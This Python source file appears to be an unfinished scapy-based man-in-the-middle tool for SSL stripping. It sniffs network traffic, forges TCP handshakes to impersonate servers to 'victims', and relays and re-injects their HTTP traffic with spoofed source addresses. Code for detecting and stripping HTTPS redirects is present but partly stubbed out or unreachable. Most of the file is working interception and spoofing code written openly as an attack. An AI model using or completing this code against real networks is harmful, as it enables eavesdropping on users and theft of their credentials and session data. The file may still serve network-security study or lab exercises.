from typing import Optional

from scapy.all import sniff
from scapy.arch import get_if_hwaddr
from scapy.layers.http import HTTP, RESPONSE_HEADERS, HTTPResponse, HTTPRequest
from scapy.layers.inet import IP, TCP, UDP
from scapy.layers.l2 import getmacbyip, Ether
from scapy.packet import Packet, Raw
from scapy.plist import PacketList
from scapy.sendrecv import send, AsyncSniffer, sendp, sr, sr1
from datastructures import *
from packet_helper import *

import socket, secrets

HTTP_PORTS = [80, 8080]
HTTPS_PORTS = [443, 8443]

iface = "eth0" # TODO: Make this changeable, e.g. from args
own_mac = get_if_hwaddr(iface)

handling = set()
connections: dict[tuple[SocketData, SocketData], Connection] = {}

def listen_for_tcp_port_80(count=1) -> PacketList:
    pkt = sniff(
        filter="tcp port 80 or tcp port 8080",
        count=count,
        timeout=60,
    )

    return pkt

def listen_for_https_redirect(victim_socket: SocketData,
                              server_socket: SocketData) -> Optional[PacketList]:

    for i in range(0, 10):
        # See rules for filter: https://biot.com/capstats/bpf.html
        pkt = sniff(
            filter=f"dst host {victim_socket.ip} and dst port {victim_socket.port} "
                   f"and src host {server_socket.ip} and src port {server_socket.port}",
            count=1,
            timeout=60,
        )

        if not pkt[0].haslayer(HTTPResponse):
            continue

        http_req = pkt[0].getlayer(HTTPResponse)
        status_code = http_req.Status_Code

        print(f"Got HTTP response with status code {status_code}")

        if status_code == b'301' or status_code == b'302':
            print(f"Got a redirect to {http_req.Location}")
            return pkt


    return None

def is_https_redirect(pkt: Packet) -> bool:
    if not pkt.haslayer(HTTPResponse):
        return False

    http_resp = pkt[HTTPResponse]
    status_code = http_resp.Status_Code

    print(f"Got HTTP response with status code {status_code}")

    if status_code == b'301' or status_code == b'302':
        location = http_resp.Location.decode() # Convert to str as the location is in bytes
        print(f"Got a redirect to {location}")

        if location.startswith("https://") or any(location.endswith(f":{port}") for port in HTTPS_PORTS):
            return True

    return False

def start_ssl_stripping(victim: SocketData, server: SocketData, pkt: Packet) -> None:
    handling.add((victim, server))
    raise NotImplementedError("TODO")

def handle_ssl_stripping(victim: SocketData, server: SocketData, pkt: Packet) -> None:
    # Idea: have this run on a separate thread for every victim, socket pair
    # Potentially interesting: https://scapy.readthedocs.io/en/stable/usage.html#send-and-receive-packets-sr
    raise NotImplementedError("TODO")

def transmit_to_real_destination(pkt: Packet) -> None:
    """
    Resolves the proper MAC address for pkt's real destination and sends it
    :param pkt: The packet to send
    :return: None
    """
    if not pkt.haslayer(IP):
        return

    dest = pkt[IP].dst
    dest_mac = getmacbyip(dest)

    if dest_mac is None:
        print(f"Could not resolve MAC address for {dest}")
        return

    print(f"MAC for {dest} = {dest_mac}")

    copied_ip_layer = pkt[IP].copy() # Copy everything but link layer
    del copied_ip_layer[IP].chksum # Delete checksum to have scapy recalculate it
    del copied_ip_layer[TCP].chksum

    # Construct new packet to transmit to proper destination
    to_send = Ether(src=own_mac, dst=dest_mac) / copied_ip_layer
    # print("================ after ================")
    # to_send.show()
    print(f"sending on {dest_mac}")
    sendp(to_send, iface=iface)

# def create_connection(victim: SocketData, server: SocketData) -> Connection:
#     sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
#     sock.connect(())
#     # server.setsockopt(socket.SOL_IP, socket.IP_TRANSPARENT, 1)
#     server.bind((host, port))

def is_tcp_syn(pkt: Packet) -> bool:
    return bool(pkt.haslayer(TCP) and pkt.haslayer(IP) and pkt[TCP].flags == "S")

def handle_syn(pkt: Packet) -> None:
    # Open connection with real server and act as server to victim
    victim = SocketData(pkt[IP].src, pkt[IP].sport)
    server = SocketData(pkt[IP].dst, pkt[IP].dport)

    print(f"Handling syn from {victim}")

    pair = (victim, server)
    if pair in connections:
        return

    seq_to_vic = secrets.randbits(32) # Pick a random sequence number to send to victim
    # Create the connection
    connection = Connection(
        victim=victim,
        server=server,
        seq_to_victim=seq_to_vic,
        seq_from_victim=pkt[TCP].seq + 1 # Already account for increment by syn ack
    )
    connections[pair] = connection

    print(f"Sending syn ack to {victim}")
    # Send sync ack to victim and wait for its response
    syn_ack = (
        IP(dst=victim.ip, src=server.ip) # Set source ip otherwise client will reset as source is not the expected IP
        / TCP(sport=server.port, dport=victim.port, seq=seq_to_vic, ack=connection.seq_from_victim, flags="SA")
    )

    # sr1 = send_receive 1 pkt
    ack = sr1(syn_ack, verbose=False, iface=iface)
    print(f"Received from {victim}: {ack}")

    # Check sequence numbers
    if ack and ack.haslayer(TCP) and ack[TCP].flags == "A":
        if ack[TCP].seq == connection.seq_from_victim and ack[TCP].ack == seq_to_vic + 1:
            connection.seq_to_victim += 1
            print(f"Completed handshake with {victim}")
        else:
            print(f"Incorrect ack/seq numbers from {victim}, sending reset")
            send_reset(connection, iface)
            connections.pop(pair)
            return


def handle_http_request(pkt: Packet, connection: Connection):
    print(f"Handling HTTP request: {connection}")
    s = connection.server
    v = connection.victim

    # Send http to server
    with socket.create_connection((s.ip, s.port)) as sock:
        print(f"Created server connection (i.e. to {s})")
        pkt.show()

        # Send the whole HTTP request to the server
        # Should ensure that the headers are the same, e.g. for if cookies are used
        sock.sendall(pkt[HTTPRequest].original)

        response = b""
        while True:
            data = sock.recv(1024)
            if not data:
                break

            response += data

        print(f"Received response:\"{response.decode()}\n\"\n\n Preparing to transmit to {v}")

        # Update seq and ack
        connection.seq_to_victim = pkt[TCP].ack
        connection.seq_from_victim = pkt[TCP].seq + len(bytes(pkt[TCP].payload))

        # Send captured data to victim
        response_pkt = (
            IP(dst=v.ip, src=s.ip) /
            TCP(dport=v.port, sport=s.port, seq=connection.seq_to_victim, ack=connection.seq_from_victim, flags="PA") /
            Raw(load=response)
        )

        # Update for next packet
        connection.seq_to_victim += len(response)

        send(response_pkt, verbose=True, iface=iface)
        print("Response sent")


def handle_http_response(pkt: Packet, connection: Connection):
    raise Exception("Received response :)")


def handle_sniffed_packet(pkt: Packet) -> None:
    if not pkt.haslayer(TCP) or not pkt.haslayer(IP):
        print(f"No TCP ({pkt.haslayer(TCP)=}) or IP ({pkt.haslayer(IP)=}), sending...")
        send(pkt, verbose=False)
        return
    print(f"Received TCP+IP packet from {pkt[IP].src}:{pkt[TCP].sport} to {pkt[IP].dst}:{pkt[TCP].dport}")

    # Assume destination is server and sender is (potential) victim
    server: SocketData = SocketData(pkt[IP].dst, pkt.dport)
    victim: SocketData = SocketData(pkt[IP].src, pkt.sport)

    # Only care for HTTP(S) traffic
    if not (victim.port in HTTPS_PORTS + HTTP_PORTS or server.port in HTTP_PORTS + HTTPS_PORTS):
        send(pkt, verbose=False)
        return
    else:
        print("Packet is HTTP(S) traffic")

    if pkt[TCP].sport in [80, 8080]:
        # Swap victim and server if source was an HTTP(S) port
        server, victim = victim, server

    if is_tcp_syn(pkt):
        handle_syn(pkt)
        return

    conn = connections.get((victim, server), None)
    if not conn:
        send(pkt, verbose=False, iface=iface)
        return

    if pkt.haslayer(HTTPRequest):
        handle_http_request(pkt, conn)
    elif pkt.haslayer(HTTPResponse):
        handle_http_response(pkt, conn)
    else:
        print(f"Unsure what to do with packet {pkt}, ignoring it....")
        pkt.show()
        # send(pkt, verbose=False, iface=iface)

    # TODO: Continue with ssl stripping, e.g. with the previous code below
    # TODO: Remove demo code and clean up
    # TODO: Handle connection closures
    # TODO: Maybe multi-threading or async?
    return
    if is_https_redirect(pkt):
        if (victim, server) not in handling:
            print(f"Starting ssl-stripping for ({victim=}, {server=})")
            start_ssl_stripping(victim, server, pkt)
        else:
            # Ignore if it is an HTTPS redirect which we are already stripping, we do not want the victim
            # to learn of the https server's existence
            print("HTTPS redirect but already performing ssl-stripping")
        return
    else:
        print("Not a HTTPS redirect")

    if (victim, server) in handling:
        handle_ssl_stripping(victim, server, pkt)
        return

    # All other cases are not interesting for our purposes, so send them on their way
    print(f"Uninteresting packet: {pkt.summary()}")
    # print("================ before ================")
    # pkt.show()
    transmit_to_real_destination(pkt)


def main():
    own_ip = socket.gethostbyname(socket.gethostname())
    print(f"{own_ip=}")
    print(f"{own_mac=}")
    print(f"{iface=}")

    # Only listen for tcp and ignore packets to/from local machine
    sniffer = AsyncSniffer(prn=handle_sniffed_packet, filter=f"tcp and not host {own_ip} and not ether src host {own_mac}")

    try:
        print("Starting sniffer...")
        sniffer.start()
        print("Sniffer started")
        sniffer.join()
    except KeyboardInterrupt:
        print("Stopping...")
        sniffer.stop()

        print("Clearing connections...")
        for conn in connections.values():
            send_reset(conn, iface)

    # try:
    #     packets = listen_for_tcp_port_80()
    #
    #     pkt = packets[0]
    #     print(pkt.show())
    #     victim = SocketData(pkt.getlayer(IP).src, pkt.sport)
    #     server = SocketData(pkt.getlayer(IP).dst, pkt.dport)
    #
    #     print(f"Got TCP packet from {victim.ip}:{pkt.sport}")
    #
    #     # This can be any response currently, not just an HTTPS redirect
    #     print("Listening for redirect, if there is no expected response, keep requesting the server via http, the script will stop after 10 packets")
    #     redirect = listen_for_https_redirect(victim, server)
    #     if redirect is not None:
    #         print(f"Got a response from the server: {redirect[0].getlayer(IP).src}:{redirect[0].sport}")
    #
    #     # print(redirect.show())
    #
    #
    #     # TODO: Fix keyboard interrupts not stopping the program
    #     # TODO: Actual MitM; pass captured traffic to proper receiver
    #     # TODO: Have attacker (this) actually act as victim to the server by
    #     #  sending the HTTPS traffic and sending/receiving HTTP to/from victim
    # except KeyboardInterrupt:
    #     print("Stopping packet capture...")


if __name__ == "__main__":
    main()
